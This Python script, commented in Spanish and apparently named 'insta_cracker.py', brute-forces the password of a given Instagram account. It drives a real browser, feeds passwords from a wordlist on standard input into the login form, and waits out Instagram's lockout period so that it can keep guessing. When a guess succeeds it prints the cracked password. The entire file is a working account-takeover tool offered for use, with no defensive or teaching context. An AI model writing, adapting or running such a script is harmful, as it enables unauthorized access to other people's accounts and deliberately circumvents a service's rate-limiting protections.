#!/bin/python
from splinter import Browser
import time
import sys

wait_time = (11 * 60 + 35)  # 11 mins 35 secs
problem_logging_in = "There was a problem logging you into Instagram. Please try again soon."

def logInSuccess(browser):
    user_err_msg = "The username you entered doesn't belong to an account. Please check your username and try again."
    pass_err_msg = "Sorry, your password was incorrect. Please double-check your password."
    return not (browser.is_text_present(user_err_msg) or browser.is_text_present(pass_err_msg))

def find_login_button(browser):
    # Intenta varios textos comunes para el botón de login
    for text in ["Log in", "Log In", "Iniciar sesión"]:
        buttons = browser.find_by_text(text)
        if buttons:
            print(f"[+] Botón '{text}' encontrado.")
            return buttons.first
    return None

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Uso: python insta_cracker.py usuario")
        sys.exit(1)

    account_username = sys.argv[1]
    correctPassword = None

    with Browser('firefox', headless=False) as browser:
        browser.visit('https://www.instagram.com')
        time.sleep(5)  # Esperar que cargue la página

        login_button = find_login_button(browser)
        if not login_button:
            print("[-] Timeout esperando el botón inicial 'Log in'. Saliendo.")
            sys.exit(1)

        print("[*] Haciendo click en el botón inicial de login...")
        browser.evaluate_script("arguments[0].click();", login_button._element)
        time.sleep(5)  # Esperar que cargue el formulario

        username_form = browser.find_by_name('username').first
        password_form = browser.find_by_name('password').first

        username_form.fill(account_username)

        for password in sys.stdin:
            password = password.strip()
            if len(password) < 6:
                print(f"[-] Saltando contraseña demasiado corta: {password}")
                continue

            print(f"[*] Probando contraseña: {password}")
            password_form.clear()
            password_form.fill(password)

            login_button = find_login_button(browser)
            if not login_button:
                print("[-] No se encontró el botón 'Log in' para enviar el formulario. Intentando siguiente contraseña.")
                continue

            browser.evaluate_script("arguments[0].click();", login_button._element)
            time.sleep(7)  # Esperar respuesta login

            if browser.is_text_present(problem_logging_in):
                print("[!] Instagram bloqueó intentos. Esperando timeout...")
                time.sleep(wait_time)
                print("[*] Timeout terminado, reanudando...")
                # Recargar la página y volver a empezar login
                browser.visit('https://www.instagram.com')
                time.sleep(5)
                login_button = find_login_button(browser)
                if not login_button:
                    print("[-] No se encontró botón 'Log in' luego del timeout. Saliendo.")
                    sys.exit(1)
                browser.evaluate_script("arguments[0].click();", login_button._element)
                time.sleep(5)
                username_form = browser.find_by_name('username').first
                password_form = browser.find_by_name('password').first
                username_form.fill(account_username)
                continue

            if logInSuccess(browser):
                correctPassword = password
                break

        if correctPassword is None:
            print("[-] No se encontró la contraseña correcta.")
        else:
            print(f"[+] Contraseña encontrada para usuario {account_username}: {correctPassword}")
